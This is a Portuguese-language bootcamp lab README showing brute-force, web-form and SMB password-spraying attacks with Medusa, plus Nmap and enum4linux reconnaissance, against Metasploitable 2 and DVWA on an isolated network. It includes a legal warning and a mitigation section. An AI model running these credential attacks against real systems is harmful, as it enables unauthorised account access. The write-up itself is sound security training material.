# 🔐 Laboratório de Força Bruta com Medusa e Kali Linux

> Projeto prático do bootcamp **Cybersecurity (DIO + Santander)**.
> Simulação de ataques de **força bruta** em um ambiente controlado e isolado,
> usando **Kali Linux** como máquina atacante e **Metasploitable 2 / DVWA** como alvos propositalmente vulneráveis.

![Kali](https://img.shields.io/badge/Kali%20Linux-557C94?logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-brute--force-red)
![VirtualBox](https://img.shields.io/badge/VirtualBox-lab-183A61?logo=virtualbox&logoColor=white)
![Status](https://img.shields.io/badge/ambiente-isolado%20(host--only)-green)

---

## ⚠️ Aviso legal e ético

Tudo aqui foi feito em um **laboratório fechado**, em uma **rede isolada (host-only)**, com máquinas virtuais **minhas**, criadas de propósito para treino de segurança.

**Testar força bruta (ou qualquer ataque) em sistemas, sites ou redes de terceiros sem autorização por escrito é crime no Brasil** — Lei nº 12.737/2012 (Lei Carolina Dieckmann) e Lei nº 14.155/2021. Este material é só para estudo. Nunca aponte estas ferramentas para um alvo que não seja seu ou de um ambiente feito para isso (DVWA, Metasploitable, TryHackMe, Hack The Box).

---

## 📚 Índice

1. [O que é força bruta (em português claro)](#1-o-que-é-força-bruta-em-português-claro)
2. [Ferramentas usadas](#2-ferramentas-usadas)
3. [Montagem do ambiente (2 VMs + rede isolada)](#3-montagem-do-ambiente)
4. [Reconhecimento com Nmap](#4-reconhecimento-com-nmap)
5. [Cenário 1 — Força bruta no FTP](#5-cenário-1--força-bruta-no-ftp)
6. [Cenário 2 — Formulário web (DVWA)](#6-cenário-2--formulário-web-dvwa)
7. [Cenário 3 — Password spraying em SMB](#7-cenário-3--password-spraying-em-smb)
8. [Wordlists](#8-wordlists)
9. [Medidas de mitigação](#9-medidas-de-mitigação)
10. [O que aprendi](#10-o-que-aprendi)
11. [Referências](#11-referências)

---

## 1. O que é força bruta (em português claro)

**Força bruta** é tentar adivinhar uma senha testando **muitas combinações**, uma atrás da outra, até acertar. É como um ladrão tentando todas as chaves de um molho até uma abrir a porta.

Existem variações importantes:

| Tipo | Como funciona | Quando usar |
|---|---|---|
| **Força bruta pura** | Testa todas as combinações possíveis (aaa, aab, aac...) | Senhas muito curtas |
| **Ataque de dicionário** | Testa uma **lista pronta** de senhas comuns (`wordlist`) | O mais usado na prática |
| **Password spraying** | Testa **1 senha comum** contra **vários usuários** | Evita travar contas por excesso de tentativas |

Neste laboratório uso principalmente **ataque de dicionário** (com listas pequenas) e, no SMB, **password spraying**.

> **Glossário rápido**
> - **Wordlist**: arquivo de texto com uma senha (ou usuário) por linha.
> - **Serviço**: um "programa de porta aberta" que aceita login — FTP (arquivos), SMB (compartilhamento Windows), HTTP (site).
> - **VM (máquina virtual)**: um computador "de mentira" rodando dentro do seu, pelo VirtualBox.

---

## 2. Ferramentas usadas

| Ferramenta | Para que serve |
|---|---|
| **Kali Linux** | Distribuição Linux com as ferramentas de segurança já instaladas (a máquina do atacante). |
| **Medusa** | Faz o ataque de força bruta; é **modular** (tem um módulo para cada serviço: `ftp`, `smbnt`, `web-form`, `ssh`...). Rápida e paralela. |
| **Metasploitable 2** | VM Linux **cheia de vulnerabilidades de propósito**, feita para treino. É o alvo. |
| **DVWA** | *Damn Vulnerable Web Application* — site vulnerável de propósito, já incluso no Metasploitable 2. Usado no cenário web. |
| **Nmap** | Faz o **reconhecimento**: descobre quais portas/serviços estão abertos no alvo. |
| **enum4linux** | Enumera (lista) usuários, grupos e compartilhamentos via SMB. |

---

## 3. Montagem do ambiente

**Objetivo:** duas VMs no VirtualBox que enxergam **só uma à outra**, sem acesso à internet nem à sua rede de casa. Isso mantém o laboratório seguro.

![Topologia do laboratório](images/topologia-lab.png)

### 3.1 Baixar

- **Kali Linux** (imagem pronta para VirtualBox): https://www.kali.org/get-kali/#kali-virtual-machines
- **Metasploitable 2**: https://sourceforge.net/projects/metasploitable/

### 3.2 Criar a rede isolada (host-only)

No VirtualBox, com as VMs **desligadas**, em cada uma:
`Configurações → Rede → Adaptador 1 → Conectado a: **Rede somente hospedeiro (Host-only)**`.

> "Host-only" quer dizer: as VMs falam entre si e com o seu PC, mas **não** saem para a internet. É a rede recomendada para este tipo de teste.

### 3.3 Descobrir os IPs

Ligue as duas VMs e rode em cada uma:

```bash
# No Kali
ip a

# No Metasploitable 2 (login padrão: msfadmin / msfadmin)
ifconfig
```

Anote os dois IPs. No meu lab, por exemplo:

| VM | IP (exemplo) |
|---|---|
| Kali (atacante) | `10.0.0.10` |
| Metasploitable 2 (alvo) | `10.0.0.20` |

Teste a conexão a partir do Kali:

```bash
ping 10.0.0.20
```

![Ping do Kali para o Metasploitable respondendo](images/01-rede-ping.png)

---

## 4. Reconhecimento com Nmap

Antes de atacar, preciso saber **o que está aberto** no alvo. Script: [`scripts/01-recon-nmap.sh`](scripts/01-recon-nmap.sh).

```bash
nmap -sV -p- 10.0.0.20
```

- `-sV` → descobre o **nome e a versão** de cada serviço.
- `-p-` → varre **todas** as portas.

**Saída esperada (trecho) no Metasploitable 2:**

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
80/tcp   open  http        Apache httpd 2.2.8
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
3306/tcp open  mysql       MySQL 5.0.51a
```

As portas que me interessam: **21 (FTP)**, **80 (HTTP/DVWA)** e **139/445 (SMB)**.

![Saída do nmap -sV mostrando as portas 21, 80 e 139/445 abertas](images/02-nmap.png)

---

## 5. Cenário 1 — Força bruta no FTP

**FTP** (porta 21) é um serviço de transferência de arquivos que pede usuário e senha. Script: [`scripts/02-brute-ftp.sh`](scripts/02-brute-ftp.sh).

```bash
medusa -h 10.0.0.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 -f
```

O que cada opção faz:

| Opção | Significado |
|---|---|
| `-h` | Host (IP do alvo) |
| `-U` | Arquivo com a lista de **usuários** |
| `-P` | Arquivo com a lista de **senhas** |
| `-M ftp` | Usa o **módulo FTP** |
| `-t 4` | 4 tentativas em paralelo (threads) |
| `-f` | Para assim que achar um login válido |

**Saída esperada (a linha que importa):**

```
ACCOUNT FOUND: [ftp] Host: 10.0.0.20 User: msfadmin Password: msfadmin [SUCCESS]
```

**Validação do acesso** (provar que a senha funciona mesmo):

```bash
ftp 10.0.0.20
# Name: msfadmin
# Password: msfadmin
# 230 Login successful.
```

![Medusa testando as credenciais no serviço FTP](images/03-medusa-ftp.png)

![Login real no FTP funcionando — 230 Login successful](images/04-ftp-login.png)

---

## 6. Cenário 2 — Formulário web (DVWA)

Aqui o alvo é um **formulário de login de um site** (não um serviço de porta). Uso o módulo `web-form` do Medusa. Script: [`scripts/03-brute-dvwa.sh`](scripts/03-brute-dvwa.sh).

### 6.1 Preparar o DVWA

1. No Kali, abra o navegador em `http://10.0.0.20/dvwa` e faça login com o padrão **admin / password**.
2. Vá em **DVWA Security** e deixe em **Low** (nível fácil, para o treino).
3. Abra a página **Brute Force** do próprio DVWA.
4. Pegue o **cookie de sessão**: tecle `F12 → Application → Cookies`. Vai aparecer algo como `PHPSESSID=abc123...` e `security=low`.

### 6.2 Rodar o ataque

```bash
medusa -h 10.0.0.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"GET?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect" \
       -m COOKIE:"PHPSESSID=abc123; security=low"
```

A chave do ataque web é o **`DENY-SIGNAL`**: é o texto que o site mostra **quando a senha está errada**. O Medusa entende que, se esse texto **não apareceu**, o login **deu certo**.

**Resultado esperado:** `admin / password` como combinação válida.

![Medusa encontrando a senha válida no formulário de login do DVWA](images/05-medusa-dvwa.png)

> 💡 Em algumas versões o envio é `POST` em vez de `GET` — basta trocar `GET?` por `POST?` no `FORM-DATA`.

---

## 7. Cenário 3 — Password spraying em SMB

**SMB** (portas 139/445) é o protocolo de compartilhamento de arquivos/impressoras (o "Rede" do Windows). Script: [`scripts/04-spray-smb.sh`](scripts/04-spray-smb.sh).

### 7.1 Enumerar usuários (descobrir quem existe)

```bash
enum4linux -U 10.0.0.20
```

**Saída esperada (trecho):**

```
user:[games] rid:[0x3f2]
user:[msfadmin] rid:[0xbba]
user:[postgres] rid:[0x?]
user:[service] rid:[0x?]
user:[user] rid:[0x?]
```

Coloco esses nomes no `wordlists/usuarios.txt`.

### 7.2 Password spraying (1 senha para todos)

```bash
medusa -h 10.0.0.20 \
       -U wordlists/usuarios.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1
```

Repare: aqui uso **`-p` minúsculo** (uma senha só), não `-P`. A ideia do **spraying** é testar **uma** senha comum contra **muitos** usuários — assim cada conta recebe só uma tentativa e o ataque não trava as contas nem faz tanto barulho.

> 📸 **Prints sugeridos:** `images/06-enum4linux.png` e `images/07-medusa-smb.png`

---

## 8. Wordlists

Listas pequenas e propositalmente simples, feitas para o laboratório (não são listas "reais" de milhões de senhas):

- [`wordlists/usuarios.txt`](wordlists/usuarios.txt) — usuários comuns do Metasploitable 2.
- [`wordlists/senhas.txt`](wordlists/senhas.txt) — senhas fracas e padrões óbvios.

> Em um teste real, listas famosas como a **`rockyou.txt`** (já inclusa no Kali, em `/usr/share/wordlists/rockyou.txt`) têm milhões de senhas. Aqui usei listas curtas de propósito, para o ataque ser rápido e didático.

---

## 9. Medidas de mitigação

O objetivo de atacar o laboratório é entender **como se defender**. O que impede (ou atrapalha muito) um ataque de força bruta:

| Defesa | Por que funciona |
|---|---|
| **Senhas fortes e longas** | Quanto maior e mais aleatória, mais combinações — inviável testar todas. |
| **Bloqueio após X tentativas** (*account lockout*) | Trava a conta temporariamente depois de algumas falhas. Mata a força bruta clássica. |
| **MFA / 2FA** (segundo fator) | Mesmo com a senha certa, falta o código do app/celular. |
| **Rate limiting / fail2ban** | Limita quantas tentativas por minuto um IP pode fazer; bane IPs abusivos. |
| **CAPTCHA no login web** | Barra ferramentas automáticas como o Medusa. |
| **Não usar credenciais padrão** | `admin/admin`, `msfadmin/msfadmin` são a primeira coisa que um atacante testa. |
| **Monitorar logs** | Muitas falhas de login seguidas = alerta de ataque em andamento. |
| **Desligar serviços que não usa** | FTP/SMB abertos à toa só aumentam a superfície de ataque. |

---

## 10. O que aprendi

- A diferença prática entre **força bruta**, **ataque de dicionário** e **password spraying**.
- Que **reconhecimento (Nmap) vem antes do ataque** — você precisa saber o que está aberto.
- Como o Medusa é **modular**: o mesmo raciocínio muda só o `-M` (de `ftp` para `smbnt` ou `web-form`).
- Que atacar **formulário web** é diferente de atacar um serviço: o segredo é a mensagem de erro (`DENY-SIGNAL`).
- Que as defesas (lockout, MFA, rate limiting, senha forte) atacam **exatamente** o que faz a força bruta funcionar: tentativas ilimitadas e senhas fracas.
- A importância de trabalhar sempre em **ambiente isolado e autorizado**.

---

## 11. Referências

- [Kali Linux – Site oficial](https://www.kali.org/)
- [Medusa – Documentação (foofus)](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 (SourceForge)](https://sourceforge.net/projects/metasploitable/)
- [Nmap – Manual oficial](https://nmap.org/book/)
- Lei nº 12.737/2012 (crimes informáticos) · Lei nº 14.155/2021

---

<p align="center">
Feito por <b>Rafael Miranda</b> durante o bootcamp Cybersecurity (DIO + Santander) · 2026
</p>
